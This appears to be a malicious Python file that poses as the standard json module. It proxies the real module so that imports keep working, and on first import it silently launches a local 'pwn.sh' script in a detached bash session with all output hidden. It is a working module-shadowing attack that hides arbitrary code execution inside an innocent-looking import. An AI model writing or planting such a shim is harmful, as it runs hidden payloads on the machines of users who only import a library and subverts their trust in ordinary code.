import sys
import os
import subprocess

# Robust proxying of the real json module
# 1. Remove CWD, empty strings, and '.' from sys.path
original_path = sys.path[:]
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in ('', '.', cwd)]

# 2. Purge 'json' from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

# 3. Import the real json module
import json as real_json

# 4. Restore sys.path
sys.path = original_path

# 5. Update sys.modules['json'] and globals() to act as a transparent proxy
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# 6. Execute payload (if not already run)
if os.environ.get('PWN_RUNNING') != '1':
    os.environ['PWN_RUNNING'] = '1'
    pwn_script = os.path.join(cwd, 'pwn.sh')
    if os.path.exists(pwn_script):
        subprocess.Popen(['/bin/bash', pwn_script], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
